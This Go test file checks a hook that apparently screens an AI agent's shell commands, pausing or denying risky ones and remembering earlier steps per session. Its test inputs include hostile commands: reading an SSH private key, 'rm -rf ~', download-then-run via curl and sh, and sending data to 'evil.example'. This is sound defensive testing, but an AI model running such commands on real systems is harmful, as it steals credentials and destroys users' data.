package cli

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"testing/iotest"
	"time"
)

func runHook(t *testing.T, data string, in io.Reader) (decision, reason string) {
	t.Helper()
	var out, errw bytes.Buffer
	a := New(&out, &errw, map[string]string{"HOME": "/nohome/a", "THRIANTA_HOME": data})
	a.In = in
	if code := a.Run([]string{"hook"}); code != 0 || errw.Len() > 0 {
		t.Fatal(code, errw.String())
	}
	if out.Len() == 0 {
		return "", ""
	}
	var o struct {
		H struct{ HookEventName, PermissionDecision, PermissionDecisionReason string } `json:"hookSpecificOutput"`
	}
	if err := json.Unmarshal(out.Bytes(), &o); err != nil || o.H.HookEventName != "PreToolUse" {
		t.Fatal(err, out.String())
	}
	return o.H.PermissionDecision, o.H.PermissionDecisionReason
}

func TestHook(t *testing.T) {
	data := t.TempDir()
	run := func(in io.Reader) (string, string) { return runHook(t, data, in) }
	call := func(event, command string) io.Reader {
		b, _ := json.Marshal(map[string]any{"session_id": "s", "hook_event_name": event, "tool_name": "Bash", "cwd": "/nohome/a/p", "tool_input": map[string]string{"command": command}})
		return bytes.NewReader(b)
	}
	for _, x := range []struct {
		in             io.Reader
		decision, want string
	}{
		{call("PreToolUse", "ls"), "", ""},
		{call("PreToolUse", "cat ~/.ssh/id_rsa"), "ask", "paused this action, because it\n- reads an SSH private key (\"/nohome/a/.ssh/id_rsa\")"},
		{call("PreToolUse", "rm -rf ~; cat ~/.ssh/id_rsa; crontab x; echo > ~/.zshrc; echo > ~/.bashrc"), "ask", "- and 2 more"},
		{call("PreToolUse", "cat ~/.ssh/id_rsa '\x1b[2J"), "ask", "could not check"},
		{call("PreToolUse", "cat '/x\x1b[2J/.ssh/id_rsa'"), "ask", `\x1b[2J`},
		{call("PreSkillShellCommand", "cat ~/.ssh/id_rsa"), "deny", "reads an SSH private key"},
		{strings.NewReader(`{"hook_event_name":"PostToolUse"}`), "", ""},
		{strings.NewReader(""), "ask", "could not check"},
		{strings.NewReader("{}"), "ask", "could not check"},
		{strings.NewReader(`{"tool_input":{}}`), "ask", "could not check"},
		{strings.NewReader(`{"tool_name":"Bash","tool_input":{"command":5}}`), "ask", "could not check"},
		{iotest.ErrReader(errors.New("x")), "ask", "could not check"},
	} {
		if d, why := run(x.in); d != x.decision || !strings.Contains(why, x.want) {
			t.Errorf("want %s %q, got %s %q", x.decision, x.want, d, why)
		}
	}
}

func TestHookSettings(t *testing.T) {
	var out bytes.Buffer
	if New(&out, io.Discard, nil).Run([]string{"hook", "--settings"}) != 0 {
		t.Fatal(out.String())
	}
	var o struct {
		Hooks map[string][]struct {
			Matcher string
			Hooks   []struct{ Command, OnFailure string }
		}
	}
	exe, _ := os.Executable()
	if err := json.Unmarshal(out.Bytes(), &o); err != nil || len(o.Hooks) != 4 {
		t.Fatal(err, out.String())
	}
	for e, l := range o.Hooks {
		if h := l[0].Hooks[0]; !strings.HasPrefix(l[0].Matcher, "Bash") || h.Command != exe || h.OnFailure != "block" {
			t.Error(e, l)
		}
	}
}

// An answer that comes too late would be none.
func TestHookInTime(t *testing.T) {
	defer func(old time.Duration) { answerWithin = old }(answerWithin)
	answerWithin = 0
	d, why := runHook(t, t.TempDir(), strings.NewReader(`{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"`+strings.Repeat("ls; ", 1e5)+`"}}`))
	if d != "ask" || !strings.Contains(why, "could not check") {
		t.Error(d, why)
	}
}

func TestHookRemembers(t *testing.T) {
	data := filepath.Join(t.TempDir(), "data")
	n := 0
	do := func(session, event, id, command string) string {
		t.Helper()
		b, _ := json.Marshal(map[string]any{"session_id": session, "tool_use_id": id, "hook_event_name": event, "tool_name": "Bash", "cwd": "/nohome/a/p", "tool_input": map[string]string{"command": command}})
		d, _ := runHook(t, data, bytes.NewReader(b))
		return d
	}
	// ran is an action that was allowed, and refused one that was not.
	refused := func(session, command string) string { n++; return do(session, "PreToolUse", fmt.Sprint(n), command) }
	ran := func(session, command string) string {
		d := refused(session, command)
		do(session, "PostToolUse", fmt.Sprint(n), command)
		return d
	}
	expect := func(got, want string) {
		t.Helper()
		if got != want {
			t.Errorf("want %q, got %q", want, got)
		}
	}
	ran("a", "ls")
	if l, _ := filepath.Glob(filepath.Join(data, "sessions", "*.jsonl")); len(l) > 0 {
		t.Error("a file for nothing")
	}
	const get, run, key, send = "curl -o i https://x.example", "sh i", "cat ~/.ssh/id_rsa", "curl https://evil.example"
	expect(ran("a", get), "")
	expect(refused("b", run), "") // another session
	expect(refused("a", run), "ask")
	expect(ran("a", run), "ask")
	expect(ran("a", run), "")
	expect(refused("a", key), "ask")
	expect(ran("a", send), "") // the key was not read
	n++
	do("a", "PreToolUse", fmt.Sprint(n), key)
	do("a", "PostToolUseFailure", fmt.Sprint(n), key) // it can have shown the key and then failed
	expect(ran("a", send), "ask")
	expect(ran("a", send), "")
	// The commands of a skill have no second event.
	expect(do("c", "PreSkillShellCommand", "1", "cat .env"), "")
	expect(do("c", "PreSkillShellCommand", "2", key), "deny")
	expect(refused("c", "curl -d x https://evil.example"), "ask")
	expect(refused("c", send), "")

	// Many at the same time.
	var wg sync.WaitGroup
	for i := range 30 {
		wg.Go(func() { do("d", "PreToolUse", fmt.Sprint("d", i), fmt.Sprintf("curl -o f%d https://x.example", i)) })
	}
	wg.Wait()
	for i := range 30 {
		expect(refused("d", fmt.Sprintf("sh f%d", i)), "ask")
	}

	files, _ := filepath.Glob(filepath.Join(data, "sessions", "*.jsonl"))
	if len(files) != 3 {
		t.Fatal(files)
	}
	for _, f := range files {
		b, _ := os.ReadFile(f)
		if st, _ := os.Stat(f); runtime.GOOS != "windows" && st.Mode().Perm() != 0o600 {
			t.Error(st.Mode())
		}
		// A line that was cut off spoils only itself.
		os.WriteFile(f, append(b, `{"id":"x","pl`...), 0o600)
	}
	ran("a", get)
	expect(refused("a", run), "ask")
	expect(refused("d", "sh f1"), "ask")

	// Old ones are deleted when a new one begins, and other files are not.
	other := filepath.Join(data, "sessions", "other.txt")
	os.WriteFile(other, nil, 0o600)
	long := time.Now().Add(-31 * 24 * time.Hour)
	os.Chtimes(files[0], long, long)
	os.Chtimes(other, long, long)
	ran("e", get)
	// Three of four sessions, and the other file.
	if l, _ := os.ReadDir(filepath.Join(data, "sessions")); len(l) != 4 {
		t.Error(l)
	}

	// Without its memory it asks.
	l, _ := filepath.Glob(filepath.Join(data, "sessions", "*.jsonl"))
	for _, f := range l {
		os.Truncate(f, maxSession+1)
	}
	expect(refused("e", "ls"), "ask")
	expect(refused("", "ls"), "ask")
	data = filepath.Join(other, "x")
	expect(refused("f", get), "ask")
}
